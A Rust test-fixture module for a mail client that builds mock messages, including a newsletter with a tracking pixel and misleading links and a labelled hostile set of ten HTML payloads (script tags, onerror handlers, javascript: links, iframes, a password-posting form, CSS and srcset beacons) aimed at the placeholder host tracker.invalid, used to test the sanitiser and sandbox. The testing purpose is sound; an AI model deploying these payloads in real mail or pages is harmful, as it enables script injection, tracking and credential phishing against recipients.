//! Mock messages with HTML, inline images, attachments or hostile markup.
//!
//! Bodies are built from fixed bytes and fixed text, so every call returns the
//! same mail. The hostile set stays out of the standard fixtures: it is for
//! tests of the sanitiser and the mail sandbox.

use alcedo_core::{
    Account, AccountId, Address, BodyAttachment, CidInline, Envelope, FolderId, ListUnsubscribe,
    MessageId, PgpStatus,
};
use chrono::{DateTime, Duration, Utc};
use sha2::{Digest, Sha256};

use crate::mock::mock_thread_id;

/// The body an engine hands the reader for one message (the parts of
/// `SyncEvent::BodyReady` that come from the message itself).
#[derive(Clone, Debug, Default)]
pub struct MockBody {
    pub html: String,
    pub text: String,
    pub cids: Vec<CidInline>,
    pub attachments: Vec<MockAttachment>,
    /// The OpenPGP outcome the engine reports for this mail.
    pub pgp: PgpStatus,
    /// What its `List-Unsubscribe` header offers, if it has one.
    pub list_unsubscribe: Option<ListUnsubscribe>,
}

/// An attachment with its bytes, so a front end can serve it.
#[derive(Clone, Debug)]
pub struct MockAttachment {
    pub meta: BodyAttachment,
    pub bytes: Vec<u8>,
}

impl MockAttachment {
    pub(crate) fn new(filename: &str, mime: &str, bytes: Vec<u8>) -> Self {
        Self {
            meta: BodyAttachment {
                filename: filename.to_string(),
                mime: mime.to_string(),
                sha256: sha256_hex(&bytes),
                size: bytes.len() as u64,
            },
            bytes,
        }
    }
}

/// A mock message before it gets an id and a folder.
#[derive(Clone, Debug)]
pub struct MockMail {
    pub subject: String,
    pub from: Address,
    pub snippet: String,
    /// How long before the fixture's base time the message arrived.
    pub age: Duration,
    pub has_attachments: bool,
    pub body: MockBody,
}

impl MockMail {
    /// The unread envelope for this mail in `folder` of `account`.
    pub fn envelope(
        &self,
        account: &Account,
        folder: FolderId,
        id: MessageId,
        date: DateTime<Utc>,
    ) -> Envelope {
        Envelope {
            id,
            account_id: account.id,
            folder_id: folder,
            uid: 1,
            thread_id: mock_thread_id(id),
            date,
            subject: self.subject.clone(),
            from: vec![self.from.clone()],
            to: vec![Address {
                name: Some(account.display_name.clone()),
                email: account.email.clone(),
            }],
            cc: Vec::new(),
            reply_to: Vec::new(),
            sender: Vec::new(),
            routing: None,
            snippet: self.snippet.clone(),
            seen: false,
            flagged: false,
            answered: false,
            draft: false,
            has_attachments: self.has_attachments,
            deleted_at: None,
            account_accent: account.accent_color.clone(),
            account_avatar: account.avatar_chip(),
            size_bytes: 0,
        }
    }
}

fn sha256_hex(bytes: &[u8]) -> String {
    format!("{:x}", Sha256::digest(bytes))
}

/// A 120×60 solid blue PNG, so an inline picture is visible in screenshots.
const INLINE_PNG: [u8; 163] = [
    0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
    0x00, 0x00, 0x00, 0x78, 0x00, 0x00, 0x00, 0x3c, 0x08, 0x02, 0x00, 0x00, 0x00, 0x22, 0xcf, 0xe9,
    0xff, 0x00, 0x00, 0x00, 0x6a, 0x49, 0x44, 0x41, 0x54, 0x78, 0xda, 0xed, 0xd0, 0x41, 0x0d, 0x00,
    0x00, 0x08, 0x04, 0xa0, 0x2b, 0x65, 0x43, 0xa3, 0x1a, 0xc4, 0x16, 0xce, 0x07, 0x1b, 0x09, 0x48,
    0xf5, 0x70, 0x20, 0x0a, 0x44, 0x8b, 0x46, 0xb4, 0x68, 0xd1, 0x16, 0x44, 0x8b, 0x46, 0xb4, 0x68,
    0xd1, 0x16, 0x44, 0x8b, 0x46, 0xb4, 0x68, 0xd1, 0x88, 0x16, 0x8d, 0x68, 0xd1, 0xa2, 0x11, 0x2d,
    0x1a, 0xd1, 0xa2, 0x45, 0x23, 0x5a, 0x34, 0xa2, 0x45, 0x8b, 0x46, 0xb4, 0x68, 0x44, 0x8b, 0x16,
    0x8d, 0x68, 0xd1, 0x88, 0x16, 0x2d, 0x1a, 0xd1, 0xa2, 0x11, 0x2d, 0x5a, 0x34, 0xa2, 0x45, 0x23,
    0x5a, 0xb4, 0x68, 0x44, 0x8b, 0x46, 0xb4, 0x68, 0xd1, 0x88, 0x16, 0x8d, 0xe8, 0x5f, 0x16, 0xfb,
    0x9c, 0x62, 0x44, 0x44, 0xf7, 0x81, 0x94, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e, 0x44, 0xae,
    0x42, 0x60, 0x82,
];

const TINY_PDF: &[u8] = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n";

/// The smallest valid zip (no entries). It stands in for a `.docx`: only the
/// name, type and size matter to the screens, not the content.
const EMPTY_ZIP: [u8; 22] = [
    0x50, 0x4b, 0x05, 0x06, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
];

/// Content-ID of the inline picture in the standard set.
pub const INLINE_IMAGE_CID: &str = "offsite-photo@alcedo.mock";

/// Address the remote pictures of the standard newsletter come from. A real
/// front end must not request it until the user allows remote images.
pub const NEWSLETTER_IMAGE_URL: &str = "https://images.newsletter.invalid/banner.png";

/// Address of the tracking pixel in the standard newsletter.
pub const NEWSLETTER_PIXEL_URL: &str = "https://track.newsletter.invalid/open?u=42";

/// A newsletter link whose text names another address than this one. The
/// characters a webview escapes are there on purpose.
pub const NEWSLETTER_MISLEADING_URL: &str = "https://tracker.newsletter.invalid/go?to=a|b&c={1}";

/// A newsletter link whose text names another address, written with an
/// internationalised host and escapes in other forms than the webview reports
/// them (`%7E` for `~`, a lower-case `%2f`).
pub const NEWSLETTER_IDN_URL: &str =
    "https://b\u{fc}cher.newsletter.invalid/%7Euser/a%2fb?q=%C3%A9";

/// Address of the mail link in the standard newsletter.
pub const NEWSLETTER_MAIL_LINK: &str = "mailto:support@newsletter.invalid";

/// The three rich mails of the standard set: an HTML newsletter with remote
/// pictures and a tracking pixel, an HTML mail with an inline picture, and a
/// mail with a PDF and a Word attachment.
#[expect(clippy::too_many_lines)]
pub fn rich_standard_mails() -> Vec<MockMail> {
    let newsletter_html = format!(
        "<html><body style=\"font-family: sans-serif\">\
         <h1>Spring sale</h1>\
         <p>Take 40% off everything this week.</p>\
         <img src=\"{NEWSLETTER_IMAGE_URL}\" width=\"600\" alt=\"Spring sale banner\">\
         <p><a href=\"https://shop.newsletter.invalid/spring\">Shop the sale</a></p>\
         <p>Your account: <a href=\"{NEWSLETTER_MISLEADING_URL}\">www.bank.invalid</a></p>\
         <p>Your orders: <a href=\"{NEWSLETTER_IDN_URL}\">www.orders.invalid</a></p>\
         <p>Questions? <a href=\"{NEWSLETTER_MAIL_LINK}\">Write to support</a></p>\
         <img src=\"{NEWSLETTER_PIXEL_URL}\" width=\"1\" height=\"1\" alt=\"\">\
         </body></html>"
    );
    let inline_html = format!(
        "<html><body><p>Here is the photo from the offsite.</p>\
         <img src=\"cid:{INLINE_IMAGE_CID}\" width=\"120\" height=\"60\" alt=\"Offsite photo\">\
         <p>See you next time!</p></body></html>"
    );
    vec![
        MockMail {
            subject: "Spring sale: 40% off everything".to_string(),
            from: Address {
                name: Some("Northwind Deals".to_string()),
                email: "deals@newsletter.invalid".to_string(),
            },
            snippet: "Take 40% off everything this week.".to_string(),
            age: Duration::minutes(30),
            has_attachments: false,
            body: MockBody {
                html: newsletter_html,
                text: "Spring sale\n\nTake 40% off everything this week.\nhttps://shop.newsletter.invalid/spring\n".to_string(),
                ..MockBody::default()
            },
        },
        MockMail {
            subject: "Photos from the offsite".to_string(),
            from: Address {
                name: Some("Priya Shah".to_string()),
                email: "priya@company.io".to_string(),
            },
            snippet: "Here is the photo from the offsite.".to_string(),
            age: Duration::minutes(90),
            has_attachments: false,
            body: MockBody {
                html: inline_html,
                text: "Here is the photo from the offsite.\n\nSee you next time!\n".to_string(),
                cids: vec![CidInline {
                    sha256: sha256_hex(&INLINE_PNG),
                    mime: "image/png".to_string(),
                    bytes: INLINE_PNG.to_vec(),
                    cid: Some(INLINE_IMAGE_CID.to_string()),
                }],
                ..MockBody::default()
            },
        },
        MockMail {
            subject: "Contract and brief attached".to_string(),
            from: Address {
                name: Some("Sam Rivera".to_string()),
                email: "sam@client.org".to_string(),
            },
            snippet: "Please review both files and send me your notes.".to_string(),
            age: Duration::minutes(150),
            has_attachments: true,
            body: MockBody {
                text: "Please review both files and send me your notes.\n".to_string(),
                attachments: vec![
                    MockAttachment::new("contract.pdf", "application/pdf", TINY_PDF.to_vec()),
                    MockAttachment::new(
                        "brief.docx",
                        "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                        EMPTY_ZIP.to_vec(),
                    ),
                ],
                ..MockBody::default()
            },
        },
    ]
}

/// Address every hostile mail tries to reach. Nothing may request it. A
/// script payload requests it too, so a script that runs is counted.
pub const HOSTILE_TRACKER_URL: &str = "https://tracker.invalid/hit";

/// Origin part of [`HOSTILE_TRACKER_URL`], swapped out by
/// [`hostile_mails_reaching`].
const HOSTILE_TRACKER_ORIGIN: &str = "https://tracker.invalid";

/// One hostile HTML mail: a name for test output and the markup.
#[derive(Clone, Copy, Debug)]
pub struct HostileCase {
    pub name: &'static str,
    pub html: &'static str,
}

/// Markup that tries to run script, load remote content, navigate away or
/// submit data. Each case targets one way past the sanitiser.
pub const HOSTILE_CASES: [HostileCase; 10] = [
    HostileCase {
        name: "script-tag",
        html: "<p>Hello</p><script>new Image().src='https://tracker.invalid/hit?script-tag'</script>",
    },
    HostileCase {
        name: "onerror-handler",
        html: "<img src=\"x\" onerror=\"new Image().src='https://tracker.invalid/hit?onerror'\">",
    },
    HostileCase {
        name: "javascript-link",
        html: "<a href=\"javascript:location='https://tracker.invalid/hit?js-link'\">Click here</a>",
    },
    HostileCase {
        name: "svg-with-script",
        html: "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>new Image().src='https://tracker.invalid/hit?svg'</script><circle r=\"5\"/></svg>",
    },
    HostileCase {
        name: "meta-refresh",
        html: "<meta http-equiv=\"refresh\" content=\"0; url=https://tracker.invalid/hit\"><p>Redirecting</p>",
    },
    HostileCase {
        name: "form-post",
        html: "<form action=\"https://tracker.invalid/hit\" method=\"post\"><input name=\"pw\" type=\"password\"><button>Sign in</button></form>",
    },
    HostileCase {
        name: "nested-iframe",
        html: "<iframe src=\"https://tracker.invalid/hit\"></iframe><iframe srcdoc=\"<script>new Image().src='https://tracker.invalid/hit?srcdoc'</script>\"></iframe>",
    },
    HostileCase {
        name: "css-url-tracker",
        html: "<div style=\"background: url('https://tracker.invalid/hit')\">Styled</div><style>p { background-image: url(https://tracker.invalid/hit) }</style><p>Text</p>",
    },
    HostileCase {
        name: "srcset-tracker",
        html: "<img src=\"data:image/gif;base64,R0lGODlhAQABAAAAACw=\" srcset=\"https://tracker.invalid/hit 2x\">",
    },
    HostileCase {
        name: "stylesheet-link",
        html: "<link rel=\"stylesheet\" href=\"https://tracker.invalid/hit.css\"><p>Linked</p>",
    },
];

/// The hostile set with every tracker address moved to `origin` (for
/// example a local server that counts requests in an end-to-end test).
pub fn hostile_mails_reaching(origin: &str) -> Vec<MockMail> {
    let origin = origin.trim_end_matches('/');
    hostile_mails()
        .into_iter()
        .map(|mut mail| {
            mail.body.html = mail.body.html.replace(HOSTILE_TRACKER_ORIGIN, origin);
            mail
        })
        .collect()
}

/// Subject of [`remote_image_control_mail`].
pub const REMOTE_IMAGE_CONTROL_SUBJECT: &str = "Control: one remote image";

/// A harmless mail with one remote image on `origin`, older than every
/// hostile mail. The end-to-end sandbox test expects no request from it until
/// "Load remote images" is pressed, and one after: proof that the request
/// counter would have seen a leak.
pub fn remote_image_control_mail(origin: &str) -> MockMail {
    let origin = origin.trim_end_matches('/');
    MockMail {
        subject: REMOTE_IMAGE_CONTROL_SUBJECT.to_string(),
        from: Address {
            name: Some("Control".to_string()),
            email: "control@example.invalid".to_string(),
        },
        snippet: "One remote image".to_string(),
        age: Duration::minutes(HOSTILE_CASES.len() as i64 * 5 + 5),
        has_attachments: false,
        body: MockBody {
            html: format!(
                "<p>One remote image below.</p><img src=\"{origin}/control.png\" width=\"200\" height=\"100\" alt=\"control\">"
            ),
            text: "One remote image.".to_string(),
            ..MockBody::default()
        },
    }
}

/// Subject of [`account_photo_probe_mail`].
pub const ACCOUNT_PHOTO_PROBE_SUBJECT: &str = "Hostile: account-photo";

/// A mail that names the account's chip photo on the mail origin, in every
/// form a mail can write it (review finding 6). The address has no run key,
/// so nothing may load. Older than every hostile mail, newer than the
/// control mail. `account` is the photo's owner.
pub fn account_photo_probe_mail(account: AccountId) -> MockMail {
    let id = account.0;
    let html = format!(
        "<p>Pictures that name the account's photo.</p>\
         <img src=\"/avatar/{id}\" width=\"64\" height=\"64\" alt=\"\">\
         <img src=\"/avatar/{id}/pending\" width=\"64\" height=\"64\" alt=\"\">\
         <img src=\"../avatar/{id}?v=1\" width=\"64\" height=\"64\" alt=\"\">\
         <img src=\"alcedo-mail://localhost/avatar/{id}\" width=\"64\" height=\"64\" alt=\"\">\
         <img src=\"http://alcedo-mail.localhost/avatar/{id}\" width=\"64\" height=\"64\" alt=\"\">"
    );
    MockMail {
        subject: ACCOUNT_PHOTO_PROBE_SUBJECT.to_string(),
        from: Address {
            name: Some("Mallory".to_string()),
            email: "mallory@hostile.invalid".to_string(),
        },
        snippet: "account-photo".to_string(),
        age: Duration::minutes(HOSTILE_CASES.len() as i64 * 5),
        has_attachments: false,
        body: MockBody {
            html,
            text: "Plain-text version of account-photo.".to_string(),
            ..MockBody::default()
        },
    }
}

/// A picture the hostile account uses as its chip photo, so the probe above
/// has something to find.
pub fn hostile_account_photo() -> Vec<u8> {
    INLINE_PNG.to_vec()
}

/// The hostile set as mails, newest first, one per case.
pub fn hostile_mails() -> Vec<MockMail> {
    HOSTILE_CASES
        .iter()
        .enumerate()
        .map(|(index, case)| MockMail {
            subject: format!("Hostile: {}", case.name),
            from: Address {
                name: Some("Mallory".to_string()),
                email: "mallory@hostile.invalid".to_string(),
            },
            snippet: case.name.to_string(),
            age: Duration::minutes(index as i64 * 5),
            has_attachments: false,
            body: MockBody {
                html: case.html.to_string(),
                text: format!("Plain-text version of {}.", case.name),
                ..MockBody::default()
            },
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn standard_rich_mails_cover_remote_images_inline_image_and_attachments() {
        let mails = rich_standard_mails();
        assert_eq!(mails.len(), 3);
        let newsletter = &mails[0].body.html;
        assert!(newsletter.contains(NEWSLETTER_IMAGE_URL));
        assert!(newsletter.contains(NEWSLETTER_PIXEL_URL));
        let inline = &mails[1].body;
        assert!(inline.html.contains(&format!("cid:{INLINE_IMAGE_CID}")));
        assert_eq!(inline.cids[0].sha256, sha256_hex(&inline.cids[0].bytes));
        let attached = &mails[2];
        assert!(attached.has_attachments);
        let names: Vec<_> = attached
            .body
            .attachments
            .iter()
            .map(|a| a.meta.filename.as_str())
            .collect();
        assert_eq!(names, ["contract.pdf", "brief.docx"]);
        assert!(
            attached
                .body
                .attachments
                .iter()
                .all(|a| a.meta.size == a.bytes.len() as u64)
        );
    }

    #[test]
    fn hostile_set_has_one_mail_per_case_and_every_case_is_distinct() {
        let mails = hostile_mails();
        assert_eq!(mails.len(), HOSTILE_CASES.len());
        let mut names: Vec<_> = HOSTILE_CASES.iter().map(|c| c.name).collect();
        names.sort_unstable();
        names.dedup();
        assert_eq!(names.len(), HOSTILE_CASES.len());
    }

    #[test]
    fn every_hostile_mail_reaches_the_given_origin_and_no_other() {
        let mails = hostile_mails_reaching("http://127.0.0.1:18080/");
        for (mail, case) in mails.iter().zip(HOSTILE_CASES) {
            assert!(
                mail.body.html.contains("http://127.0.0.1:18080/hit"),
                "{}: no request to the counter",
                case.name
            );
            assert!(!mail.body.html.contains("tracker.invalid"), "{}", case.name);
        }
    }

    #[test]
    fn control_mail_is_older_than_every_hostile_mail() {
        let control = remote_image_control_mail("https://127.0.0.1:18443/");
        assert!(
            control
                .body
                .html
                .contains("https://127.0.0.1:18443/control.png")
        );
        assert!(hostile_mails().iter().all(|mail| mail.age < control.age));
    }

    #[test]
    fn the_photo_probe_comes_between_the_hostile_mails_and_the_control() {
        let probe = account_photo_probe_mail(AccountId(uuid::Uuid::nil()));
        let control = remote_image_control_mail("https://127.0.0.1:18443/");
        assert!(hostile_mails().iter().all(|mail| mail.age < probe.age));
        assert!(probe.age < control.age);
        assert!(
            probe
                .body
                .html
                .contains(&format!("/avatar/{}", uuid::Uuid::nil()))
        );
    }

    #[test]
    fn script_payloads_request_the_tracker() {
        for case in HOSTILE_CASES.iter().filter(|c| c.html.contains("<script")) {
            assert!(case.html.contains(HOSTILE_TRACKER_URL), "{}", case.name);
        }
    }

    #[test]
    fn inline_png_has_the_png_signature() {
        assert_eq!(&INLINE_PNG[..8], b"\x89PNG\r\n\x1a\n");
    }
}
